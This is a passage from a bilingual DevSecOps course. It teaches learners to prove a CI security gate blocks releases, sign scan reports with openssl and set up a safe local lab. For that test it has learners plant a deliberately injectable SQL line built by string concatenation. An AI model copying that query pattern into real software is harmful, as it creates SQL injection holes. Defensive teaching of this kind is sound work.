<p><strong>Giờ chứng minh nó chặn thật.</strong> Dùng một <strong>kho tập riêng</strong>, xoá được, đừng bao giờ dùng dự án thật. Tạo mới từ đầu: chỉ chép các tệp <code>src/</code> đã sửa, <code>package-lock.json</code>, thư mục <code>security/</code> và workflow. Đừng đẩy lịch sử của <code>tmp/dso09-labflow</code> lên. Lỗi cần cài là dòng SQL ghép chuỗi: trong <code>src/rooms.js</code>, thay dòng <code>return</code> bằng dòng này.</p>
<pre><code class="language-javascript">  return db.prepare("SELECT id, name FROM rooms WHERE name = '" + name + "'").all();</code></pre>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — cài token giả lên GitHub.</strong> Nó nằm lại trong lịch sử Git, mà cổng quét toàn bộ lịch sử nên đỏ mãi, <em>dù bạn đã xoá dòng đó</em>. Còn dòng SQL chỉ bị kiểm trong tệp hiện tại, sửa là xanh lại.</p></div>
<p>Có hai điều khác nhau cần chứng minh. Trên pull request, <code>release</code> <em>luôn</em> bị bỏ qua vì <code>if: github.ref == &#39;refs/heads/main&#39;</code>, kể cả khi cổng xanh. Nên release bị bỏ qua ở đó không chứng minh gì; chỉ trên <code>main</code> mới thấy được cổng có giữ bước phát hành lại hay không.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Phép thử 1</span><span class="lz-t">Pull request có lỗi</span><span class="lz-d"><code>gate</code> đỏ. Cho thấy cổng nhìn ra lỗi. Đừng merge.</span></div>
<div class="lz-step"><span class="lz-k">Phép thử 2</span><span class="lz-t">Đẩy lỗi lên main</span><span class="lz-d"><code>gate</code> đỏ và <code>release</code> bị bỏ qua (skipped). Cho thấy phát hành có chờ cổng.</span></div>
<div class="lz-step"><span class="lz-k">Phép thử 3</span><span class="lz-t">Sửa rồi đẩy lên main</span><span class="lz-d"><code>gate</code> xanh và <code>release</code> chạy. Cho thấy lần bỏ qua trước là do cổng.</span></div></div>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có runner của GitHub) — trên máy bạn, cần thấy:</strong> đúng ba kết quả ở trên. Làm phép thử 2 trước khi bật luật bảo vệ nhánh, vì <code>main</code> được bảo vệ sẽ từ chối đẩy thẳng. <strong>Đạt khi</strong> bạn đã thấy đủ cả ba. Sau đó, muốn khoá luôn nút merge thì đặt <code>gate</code> làm check bắt buộc trong luật bảo vệ nhánh.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1</a>: check bắt buộc, và vì sao job bị bỏ qua lại được tính là thành công. </p></div>
<p><em>Kết quả bảo mật nào</em> được quyền chặn merge hay chặn phát hành sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-9-2-cong">bài 9.2</a>.</p>
<p>Nếu khách dùng GitLab, cùng cái cổng đó trông thế này (đã đọc bằng js-yaml, không chạy). Sẽ học kỹ ở <a href="/courses/jenkins-gitlab-ci">Jenkins & GitLab CI</a> (đang soạn).</p>
<pre><code class="language-yaml">stages: [gate, release]

security-gate:
  stage: gate
  image: node:22.18.0-bookworm
  variables:
    GIT_DEPTH: "0"
    VERSION: "8.30.1"
    SHA256: "551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb"
  script:
    - file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
    - curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
    - echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
    - tar -xzf "$file" -C /usr/local/bin gitleaks
    - node security/gate.mjs .

release:
  stage: release
  image: node:22.18.0-bookworm
  needs: [security-gate]
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
  script:
    - echo "release happens here"</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> lưu thành <code>.gitlab-ci.yml</code>; trong kho tập, đẩy dòng SQL lỗi lên <code>main</code>: job <code>security-gate</code> hỏng và <code>release</code> không chạy; sửa rồi đẩy lại: <code>release</code> chạy. Ở nhánh khác <code>release</code> không hề được thêm vào pipeline, nên không chứng minh được gì về nó.</p></div>
<h3>Bước 6: giữ bằng chứng, và biết nó có bị sửa không</h3>
<p>Khách hàng và người đánh giá không nhận câu “bên em có quét rồi”. Họ đòi báo cáo của <em>đúng bản phát hành đó</em>. <strong>Chữ ký số</strong> là con dấu niêm phong: đóng bằng khoá bí mật, kiểm bằng khoá công khai tương ứng, sửa gì cũng vỡ. <code>06-ky-bao-cao.sh</code>:</p>
<pre><code class="language-bash">#!/bin/sh
# Niêm phong "bằng chứng" của một lần phát hành bằng openssl. Khoá demo, xoá sau khi chạy.
set -eu
d=tmp/dso09-bang-chung
rm -rf "$d"
mkdir -p "$d"
printf 'commit=demo123 gate=GREEN date=2026-12-08&#92;n' &gt; "$d/report.txt"
openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-256 -out "$d/key.pem" 2&gt;/dev/null
openssl pkey -in "$d/key.pem" -pubout -out "$d/pub.pem"
openssl dgst -sha256 -sign "$d/key.pem" -out "$d/report.sig" "$d/report.txt"

echo '--- verify the original report'
openssl dgst -sha256 -verify "$d/pub.pem" -signature "$d/report.sig" "$d/report.txt"

echo '--- someone edits the report'
printf 'commit=demo999 gate=GREEN date=2026-12-08&#92;n' &gt; "$d/report.txt"
openssl dgst -sha256 -verify "$d/pub.pem" -signature "$d/report.sig" "$d/report.txt" 2&gt;/dev/null ||
  echo "exit code: $?"
rm -f "$d/key.pem"</code></pre>
<pre><code class="language-bash">sh 06-ky-bao-cao.sh</code></pre>
<div class="out">--- verify the original report
Verified OK
--- someone edits the report
Verification failure
exit code: 1</div>
<p>Việc này chứng minh tệp không đổi sau khi ký. Nó không chứng minh lần quét bên trong là trung thực. Nó còn tuỳ vào hai chiếc khoá khác nhau:</p>
<table><thead><tr><th>Khoá</th><th>Ai được giữ</th><th>Làm sai thì sao</th></tr></thead><tbody><tr><td>Khoá <strong>bí mật</strong> (<code>key.pem</code>)</td><td>Chỉ người ký.</td><td>Ai lấy được nó thì sửa báo cáo rồi ký lại được; kiểm vẫn ra OK.</td></tr>
<tr><td>Khoá <strong>công khai</strong> (<code>pub.pem</code>)</td><td>Ai cũng được. Nhưng người kiểm phải lấy nó từ một nguồn tin cậy riêng.</td><td>Lấy nó ngay trong thư mục chứa báo cáo thì kẻ sửa có thể thay cả ba: báo cáo, chữ ký lẫn <code>pub.pem</code>.</td></tr></tbody></table>
<p>Trong demo, <code>pub.pem</code> nằm cạnh báo cáo chỉ để cho gọn. Ngoài thực tế, người kiểm giữ bản của riêng họ, nhận từ trước qua một kênh mà người sửa được báo cáo không đụng tới được. <a href="/courses/devsecops/learn?lessonSlug=dso-7-3-cosign">Bài 7.3</a> dạy cách ký mà không phải giữ khoá sống lâu.</p>
<h3>Cần nền gì: tự thử, đừng chỉ đếm khoá đã học</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k"><a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bảo mật web</a></span><span class="lz-v">Bạn giải thích được vì sao dán dữ liệu người dùng vào SQL là nguy hiểm, và chỉ ra cách sửa?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/github-actions/learn?lessonSlug=ga-0-5-bat-dau-tai-day">GitHub Actions</a></span><span class="lz-v">Bạn viết được workflow hai job và nói được job nào chờ job nào?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/docker/learn?lessonSlug=dk-0-5-bat-dau-tai-day">Docker</a></span><span class="lz-v">Bạn viết được Dockerfile và giải thích được ảnh khác container thế nào?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/git">Git</a></span><span class="lz-v">Bạn nói được cái gì còn lại sau khi xoá một dòng rồi commit?</span></div>
<div class="lz-layer"><span class="lz-k"><a href="/courses/testing/learn?lessonSlug=tst-0-8-bat-dau-tai-day">Kiểm thử</a></span><span class="lz-v">Bạn viết được một test đỏ trước khi sửa và xanh sau khi sửa?</span></div></div>
<p>Câu nào “chưa” cũng không phải lý do hoãn. Cứ học chương 1 và 2, đọc song song khoá tương ứng. Ba bài đáng đọc sớm: <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">bí mật sống ở đâu</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">tấn công chuỗi cung ứng vào pipeline</a>, <a href="/courses/docker/learn?lessonSlug=dk-6-5-quet-chuoi-cung-ung">quét ảnh và SBOM</a>.</p>
<h3>Lộ trình đi qua các chương</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mục 0 — định hướng và dựng lab</div><div class="lz-nsub">Bài này, rồi <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">dựng lab 0.1</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chương 1–2 — bản đồ và bí mật</div><div class="lz-nsub">Bắt đầu ở <a href="/courses/devsecops/learn?lessonSlug=dso-1-1-sdlc">1.1</a>. Dùng được nhiều nhất trong mấy tuần đầu thực tập.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chương 3–6 — tìm lỗi</div><div class="lz-nsub">Mã, thư viện, ảnh và tệp hạ tầng, ứng dụng đang chạy. Phía AppSec.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chương 7–9 — niềm tin và luật</div><div class="lz-nsub">SBOM, ký số, siết đường ống, chính sách thành mã. Phía DevSecOps và nền tảng.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Chương 10–12 — vận hành và chứng minh</div><div class="lz-nsub">Quy trình vá và chỉ số, <a href="/courses/devsecops/learn?lessonSlug=dso-11-1-thiet-ke">dự án cuối khoá</a>, phỏng vấn và chứng chỉ.</div></div></div></div>
<p>Sắp nộp đơn mà ít thời gian? Học mục 0, chương 1, 2, rồi 4, 8, 12, sau đó quay lại phần còn lại. Thứ tự này là gợi ý của khoá, không phải chuẩn ngành.</p>
<p>Ranh giới, để biết đừng tìm gì ở đây: bảo vệ lúc chạy, cloud và Kubernetes sẽ học kỹ ở <a href="/courses/cloud-container-security">Bảo mật Cloud & Container</a>; mô hình hoá mối đe doạ khi thiết kế sẽ học kỹ ở <a href="/courses/threat-modeling">Threat Modeling</a> (cả hai đang soạn).</p>
<h3>Cách học: một nhịp tuần giữ được</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Buổi A</span><span class="lz-t">Đọc và gõ lại</span><span class="lz-d">Một bài. Gõ mã, đừng dán hết.</span></div>
<div class="lz-step"><span class="lz-k">Buổi B</span><span class="lz-t">Phá nó</span><span class="lz-d">Cài một lỗi. Phép kiểm bắt được không? Cái gì lọt?</span></div>
<div class="lz-step"><span class="lz-k">Buổi C</span><span class="lz-t">Áp vào dự án của bạn</span><span class="lz-d">Thêm vào kho của chính bạn, ban đầu ở chế độ cảnh báo.</span></div>
<div class="lz-step"><span class="lz-k">Cuối tuần</span><span class="lz-t">Ghi năm dòng</span><span class="lz-d">Nó bắt gì, sót gì, một quyết định và lý do.</span></div></div>
<p>Mất bao lâu? <code>12-lich-hoc.mjs</code> là phép ước lượng thô. Số bài lấy theo mục lục lúc soạn; <strong>1,5 giờ mỗi bài là giả định</strong>, hãy đổi theo bạn.</p>
<pre><code class="language-javascript">// Ước lượng nhịp học. Mọi con số giờ là GIẢ ĐỊNH — đổi cho đúng bạn rồi chạy lại.
const lessonsPerPart = [5, 6, 7, 7, 7, 6, 6, 7, 8, 5, 6, 6, 5]; // mục 0 .. chương 12, theo mục lục
const hoursPerLesson = 1.5; // giả định: đọc + gõ lại + ghi chú
const total = lessonsPerPart.reduce((a, b) =&gt; a + b, 0);
console.log(&#96;lessons: &#36;{total}, assumed hours: &#36;{total * hoursPerLesson}&#96;);
for (const hoursPerWeek of [4, 7, 10])
  console.log(&#96;&#36;{String(hoursPerWeek).padStart(2)} h/week -&gt; &#36;{Math.ceil((total * hoursPerLesson) / hoursPerWeek)} weeks&#96;);</code></pre>
<div class="out">lessons: 81, assumed hours: 121.5
 4 h/week -&gt; 31 weeks
 7 h/week -&gt; 18 weeks
10 h/week -&gt; 13 weeks</div>
<p>Chọn nhịp mà tuần thi vẫn giữ được. Từ hôm nay giữ một thư mục <code>evidence/</code> (bằng chứng): mỗi chương thêm một lượt đỏ, một lượt xanh và năm dòng ghi chép. Cuối khoá thư mục đó là hồ sơ của bạn.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — sưu tầm tên công cụ.</strong> CV liệt kê tám máy quét chưa từng chạy sẽ đổ ngay câu hỏi đầu: “cho anh xem một cảnh báo và em đã làm gì với nó”. Một công cụ bạn đã chạy, đã chỉnh, giải thích được, đáng hơn cả danh sách. Và nhớ: chỉ quét hay tấn công thử hệ thống của chính bạn, hoặc được phép bằng văn bản.</p></div>
<p>Cách đưa dự án vào CV xem <a href="/courses/interview-prep/learn?lessonSlug=pv-1-2-du-an-cv">Phỏng vấn 1.2</a> và <a href="/courses/interview-prep/learn?lessonSlug=pv-1-3-github">Phỏng vấn 1.3</a>. Tên chứng chỉ bạn sẽ nghe: CompTIA Security+, GitHub Advanced Security, CKS. Kiểm trang chính thức trước khi trả tiền; <a href="/courses/devsecops/learn?lessonSlug=dso-12-1-chung-chi">bài 12.1</a> điểm qua chúng.</p>
<h3>Ở công ty làm thế nào</h3>
<ul><li><strong>Chặn ít, cảnh báo nhiều.</strong> Đội thường bắt đầu bằng việc chỉ chặn lỗi nghiêm trọng và mới phát sinh, rồi siết dần.</li><li><strong>Ngoại lệ có người đứng tên và ngày hết hạn</strong>, do người khác tác giả duyệt.</li><li><strong>Hạn vá theo mức nghiêm trọng</strong> (thường gọi là SLA). Con số do đội hoặc khách hàng đặt.</li><li><strong>Checklist của khách.</strong> Dự án outsourcing có thể phải đáp ứng danh sách yêu cầu bảo mật của khách, và một phần bằng chứng cho các đợt đánh giá như ISO 27001 hay SOC 2 lấy được từ đường ống.</li><li><strong>Giữ đường ống sạch:</strong> token quyền tối thiểu, action ghim cố định, thông tin đăng nhập sống ngắn thay cho khoá lưu sẵn khi nền tảng hỗ trợ (<a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">OIDC</a>).</li></ul>
<div class="note-ct"><strong>Intern tuần đầu:</strong> tìm tệp pipeline; liệt kê job nào chặn được merge hay phát hành; hỏi kết quả đỏ báo về đâu, ai phụ trách, xin ngoại lệ thế nào. Đừng sửa cổng để cho thay đổi của mình lọt qua. Thấy cổng sai thì nói, kèm log.</div>
<h3>cuongthai.com hôm nay, và khi nào một máy chủ cộng script vẫn đủ</h3>
<p>Hiện tại: ảnh được build ở máy nhà rồi đẩy lên GHCR (kho ảnh của GitHub), VPS (máy chủ ảo thuê) kéo về và tráo, deploy bằng một script chạy tay (<code>deploy-nha.sh</code>), GitHub Actions chạy lint và kiểm kiểu, bí mật nằm trong tệp <code>.env</code> trên VPS. Sau deploy có smoke test (kiểm nhanh các route cốt lõi), gặp 404 thì coi là hỏng. Vậy là đã có một cái cổng, nhưng nó hỏi “có chạy không”, chưa hỏi “có an toàn không”.</p>
<p>Với dự án một người, bước thêm hợp lý đầu tiên là quét bí mật trước commit và trên CI, cùng một phép kiểm phụ thuộc, mỗi thứ chỉ vài dòng. Bảng tổng hợp cảnh báo, hạn vá chính thức, chuỗi phê duyệt chủ yếu đáng công khi có nhiều người hoặc có khách hàng. Script trên một máy chủ không sai. Script vẫn phát hành khi phép kiểm đỏ mới sai.</p>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<h4>Intern/Fresher — Dự án chưa có phép kiểm bảo mật nào. Em thêm gì đầu tiên?</h4><ul><li><strong>Trả lời mẫu:</strong> Quét bí mật, vì thêm nhanh và khoá lộ là dùng được ngay. Quét cả lịch sử, chạy trên CI, kèm kế hoạch làm gì khi có phát hiện.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Sao không bật hết máy quét một lượt? Quá nhiều cảnh báo không ai nhận, đội sẽ quen bỏ qua màu đỏ.</li><li><strong>Lỗi hay gặp:</strong> Chỉ nói “cài công cụ”, không nói ai đọc kết quả.</li></ul>
<h4>Intern/Fresher — Một tiếng trước giờ phát hành, cổng đỏ. Em làm gì?</h4><ul><li><strong>Trả lời mẫu:</strong> Đọc cảnh báo, xem nó có thật và chạm tới được không, báo người phụ trách kèm bằng chứng. Sửa được ngay thì sửa; không thì xin người có quyền cấp ngoại lệ có hạn.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Sao không tạm tắt phép kiểm? Làm vậy mất lớp chặn cho mọi thay đổi sau và không để lại dấu vết.</li><li><strong>Lỗi hay gặp:</strong> Tự ý quyết định bỏ qua.</li></ul>
<h4>1–2 năm — DevSecOps, AppSec và Platform khác nhau thế nào?</h4><ul><li><strong>Trả lời mẫu:</strong> Một bên lo phép kiểm và luật trong đường ống; một bên lo thiết kế và mã của ứng dụng; một bên lo con đường dùng chung để các đội build và deploy. Chúng chồng nhau, ranh giới tuỳ công ty.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Sao cần nền tảng dùng chung? Mặc định an toàn đặt một lần là tới mọi kho mã.</li><li><strong>Lỗi hay gặp:</strong> Khẳng định định nghĩa cứng, đúng ở mọi nơi.</li></ul>
<h4>3+ năm — Làm sao biết chương trình bảo mật đang có tác dụng thật?</h4><ul><li><strong>Trả lời mẫu:</strong> Nhìn xu hướng: lỗi nghiêm trọng mất bao lâu được vá, bao nhiêu kho mã có cổng, bao nhiêu lỗi lọt tới máy thật, bao nhiêu ngoại lệ quá hạn. Và định kỳ cài lỗi để thử cổng.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Sao “số cảnh báo” là thước đo yếu? Đổi máy quét tốt hơn thì số tăng trong khi sản phẩm an toàn hơn.</li><li><strong>Lỗi hay gặp:</strong> Coi bảng xanh đồng nghĩa với an toàn.</li></ul>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol><li>Trong thư mục của bạn, chạy <code>00-kiem-nen.mjs</code>, <code>01-tao-du-an.mjs</code>, rồi <code>02-cong.mjs tmp/dso09-labflow 2026-12-08</code>.</li><li>Chạy <code>03-sua.mjs</code> rồi chạy lại cổng. Viết một câu: vì sao bí mật vẫn bị báo?</li><li>Chạy <code>04-chap-nhan-lich-su.mjs</code>, rồi đổi <code>expires</code> trong <code>policy.json</code> thành <code>2026-01-01</code> và chạy cổng với cùng tham số ngày như trước.</li><li>Mở một tin tuyển DevOps, DevSecOps hoặc AppSec. Ghi cạnh mỗi yêu cầu chương nào dạy, hoặc “khoá không dạy”.</li><li>Tạo <code>evidence/week0.md</code>: đề tài dự án (xem danh sách ở bài 0.8), số giờ mỗi tuần, và một việc bạn chưa làm được.</li></ol><p><strong>Đạt khi:</strong> bạn có một output kết thúc bằng <code>GATE: RED</code> vì ngoại lệ hết hạn, và tệp <code>evidence/week0.md</code> có đủ ba mục.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Security gate (cổng bảo mật)</span><span class="v">Phép kiểm có quyền chặn bước tiếp theo.</span></div>
<div class="kv"><span class="k">Exception (ngoại lệ)</span><span class="v">Giấy phép có hạn, có người duyệt, cho một cảnh báo đi qua.</span></div>
<div class="kv"><span class="k">Exit code (mã thoát)</span><span class="v">Số chương trình trả về; 0 là thành công.</span></div>
<div class="kv"><span class="k">Fingerprint (dấu vân tay phát hiện)</span><span class="v">Mã định danh một phát hiện cụ thể, để bỏ qua đúng nó.</span></div>
<div class="kv"><span class="k">Rotate (xoay bí mật)</span><span class="v">Thay bí mật mới để cái cũ hết dùng được.</span></div>
<div class="kv"><span class="k">Security champion (đầu mối bảo mật)</span><span class="v">Lập trình viên làm đầu mối bảo mật đầu tiên của đội.</span></div>
<div class="kv"><span class="k">Platform engineer (kỹ sư nền tảng)</span><span class="v">Người dựng con đường dùng chung cho các đội khác.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul><li>Đích của khoá là một sản phẩm chỉ ra được: đường ống có cổng bảo mật trên dự án của chính bạn.</li><li>DevSecOps, AppSec và Platform chồng nhau; đọc mô tả công việc chứ đừng đọc mỗi chức danh.</li><li>Cổng chỉ là thật khi cài lỗi vào thì phát hành dừng.</li><li>Thu hồi bí mật trước; bỏ qua hay viết lại lịch sử tính sau.</li><li>Ngoại lệ nào cũng cần lý do, người duyệt và ngày hết hạn.</li><li>Học bằng gõ lại, phá, áp dụng và ghi chép, theo nhịp mà tuần thi vẫn giữ được.</li></ul>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">Cách đặt các phép kiểm dọc đường ống. Đọc như tấm bản đồ trước chương 1.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-samm/" target="_blank" rel="noopener">
  <span class="lc-ico">📈</span>
  <span class="lc-body"><span class="lc-title">OWASP SAMM</span><span class="lc-sub">Mô hình độ trưởng thành bảo mật của đội; để thấy còn những việc gì ngoài công cụ.</span></span>
</a>
<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/218/final" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">NIST SP 800-218 (SSDF)</span><span class="lc-sub">Danh mục thực hành mà checklist của khách có thể dẫn tới.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Lệnh, cấu hình và tệp bỏ qua đã dùng trong bài.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions — dùng cho an toàn</span><span class="lc-sub">Hướng dẫn chính thức về quyền, ghim action và đầu vào không tin cậy.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Công cụ soát workflow phát hiện được những gì.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.1 — Lab setup: a sample repo, GitHub Actions, local scanners and a vulnerable app|||0.1 — Dựng lab: một repo mẫu, GitHub Actions, máy quét chạy tại máy và một ứng dụng có lỗ hổng",
      slug: "dso-0-1-lab",
      type: "LESSON",
      isFreePreview: true,
      description: "Dựng lab cho cả khoá: fork repo mẫu, cài và ghim công cụ quét, thử canary xem máy quét có kêu, bia tập chỉ chạy trên máy bạn và act để thử workflow.",
      // tiêu đề Gemini đề xuất (chưa dùng): 0.1 — Lab setup: a sample repo, GitHub Actions, local scanners and a vulnerable app|||0.1 — Dựng lab: repo mẫu, GitHub Actions, máy quét tại máy và ứng dụng có lỗ hổng
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Lesson 0.1 · Lab setup</span>
<h2>A lab is ready when you have watched every tool catch something, not when it has been installed</h2>
<p class="lead">Where do you practise security without hurting anyone, and how do you know a scanner that says “nothing found” is really looking? You will build one folder that holds the whole course: a sample repository, pinned tools, a deliberately broken app and a GitHub Actions workflow.</p>
<h3>The picture first: four corners of the lab</h3>
<p>Think of a school chemistry room. It has a bench where you work, instruments, a fume hood that keeps the dangerous things inside, and a logbook. A security lab has the same four things. A <strong>repository</strong> (repo: a project folder whose history Git records) is the bench. <strong>Scanners</strong> (programs that look for flaws) are the instruments. A <strong>target</strong> (an app you are allowed to attack) stays inside the fume hood: your own machine. <strong>CI</strong> (continuous integration: a server that runs checks every time code is pushed) is the logbook that never forgets a step.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Sample repositories</div><div class="lz-nsub">A fork of Spring PetClinic (Java) and your own <code>dso-lab</code> (Node.js).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Local scanners</div><div class="lz-nsub">gitleaks, Semgrep, Trivy, Syft, cosign, plus ShellCheck and actionlint.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Practice targets</div><div class="lz-nsub">A tiny LabFlow API you write yourself; OWASP Juice Shop or WebGoat in Docker.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Automation</div><div class="lz-nsub">A GitHub Actions workflow, and <code>act</code> to try it on your machine.</div></div></div></div>
<p>Final folder layout (each file appears below with its contents):</p>
<pre><code class="language-text">dso-lab/
  tools.json  check-tools.mjs  verify-download.sh  canary-secrets.mjs  smoke.mjs
  app/        server.mjs  handlers.mjs  handlers.fixed.mjs  probe.mjs
  canary/     bad-workflow.yml  bad-script.sh
  rules/      lab-semgrep.yml
  java-fork/  lab-java.yml
  .github/workflows/lab.yml
  .actrc  .gitignore  targets.compose.yml</code></pre>
<p>Three kinds of content appear here, and they are always marked. Grey result boxes were <strong>really run</strong> on the authoring machine (macOS arm64, Node 26.8.1); yours will differ in versions and timing. A command followed by “Not run in this lesson” is for you to type. Anything labelled <strong>SIMULATION</strong> is home-made code that imitates a tool; it is not that tool.</p>
<h3>Safety rules before the first command</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Rule 1 — target</span><span class="lz-v">Scan and attack only what runs on <code>127.0.0.1</code> (your own machine) or what you own and may test. A school or company website is not a target.</span></div>
<div class="lz-layer"><span class="lz-k">Rule 2 — data</span><span class="lz-v">Fake data and fake keys only. No real API key, database or mailbox ever enters the lab folder.</span></div>
<div class="lz-layer"><span class="lz-k">Rule 3 — network</span><span class="lz-v">A broken app listens only on 127.0.0.1, so the person next to you on the café Wi-Fi cannot reach it.</span></div>
<div class="lz-layer"><span class="lz-k">Rule 4 — tools</span><span class="lz-v">A scanner is also software from strangers. Take it from the official source and record its version.</span></div></div>
<div class="note-ct">Rule 2 comes from a real day. On 10/10/2026, tests and development on a personal machine ran with the real R2 storage key of cuongthai.com: test junk landed in the production bucket and 98 files had to be cleaned by hand; an automated run also sent real report e-mails, and dozens bounced from fake addresses. The fix was a storage and e-mail sandbox outside production. A lab that cannot touch real things cannot repeat this.</div>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Web Security 0.1 — a safe lab with a deliberately vulnerable app</a>: attack only inside an isolated lab of your own. This lesson goes on to the <em>pipeline</em> side: tool versions, proof that each scanner fires, and the workflow.</p></div>
<h3>Step 1: two sample repositories (Java by fork, Node.js by hand)</h3>
<p>A <strong>fork</strong> is your own copy of someone else’s repository on GitHub. It is like photocopying a textbook: you may scribble on your copy, and the original stays clean. For the Java side use <code>spring-projects/spring-petclinic</code>, the official Spring sample. Open its page, press <strong>Fork</strong>, then clone <em>your</em> copy (replace <code>YOUR_NAME</code>):</p>
<pre><code class="language-bash">git clone https://github.com/YOUR_NAME/spring-petclinic.git
cd spring-petclinic
./mvnw spring-boot:run -Dspring-boot.run.arguments=--server.port=8085</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (no network for Maven downloads) — on your machine you should see:</strong> Maven downloads libraries, then the app answers at <code>http://localhost:8085</code>. The project README asks for Java 17 or newer (a full JDK). <strong>Done when</strong> the PetClinic home page opens.</p></div>
<p>Port 8085 is on purpose: PetClinic defaults to 8080, and WebGoat further down also wants 8080.</p>
<p>For the Node.js side there is nothing to fork. Create an empty repository named <code>dso-lab</code> and write the files of this lesson into it. Typing them is the point: later chapters ask you to scan code you understand line by line.</p>
<pre><code class="language-bash">mkdir dso-lab &amp;&amp; cd dso-lab
git init -b main
mkdir -p app canary rules java-fork .github/workflows</code></pre>
<p>File <code>.gitignore</code>:</p>
<pre><code class="language-text">.env
.secrets
*.key
tmp/</code></pre>
<p><code>.gitignore</code> lists what Git must not record. Create it <strong>before</strong> the first commit: ignoring a file that is already committed does not remove it from history.</p>
<div class="callout warn"><p>Two things surprise people with forks, both covered in GitHub’s documentation. First: workflows do <strong>not</strong> run in a forked repository until you enable Actions in its <strong>Actions</strong> tab. Second, about secrets, and only for one case: a <strong>pull request sent from a fork into the original repository</strong>, with the <code>pull_request</code> event. That run does not receive the original repository’s secrets, and its <code>GITHUB_TOKEN</code> is normally read-only. It does <em>not</em> mean your fork cannot use secrets: a push inside your fork still uses the secrets you set in your fork.</p></div>
<table><thead><tr><th>What happens</th><th>Where it runs</th><th>Which secrets</th></tr></thead><tbody><tr><td>You push inside your fork</td><td>Your fork</td><td>The ones you set in your fork</td></tr>
<tr><td>Pull request from your fork into the original (<code>pull_request</code>)</td><td>The original repository</td><td>None of the original’s secrets; <code>GITHUB_TOKEN</code> normally read-only</td></tr></tbody></table>
<p>Enabling Actions is necessary but not always enough: the workflow’s triggers must also match what you did. The Java workflow of this lesson does not start on a push; step 9 shows how to run it.</p>
<h3>Step 2: install the tools, one question each</h3>
<p><strong>SAST</strong> (static application security testing) reads your code without running it, like a teacher marking homework. <strong>SCA</strong> (software composition analysis) checks the libraries you took from others, like expiry dates on bought ingredients. <strong>SBOM</strong> (software bill of materials) is the ingredient list on the packet. <strong>Signing</strong> is the tamper seal. You do not need to master any of them today; you need them installed and traceable.</p>
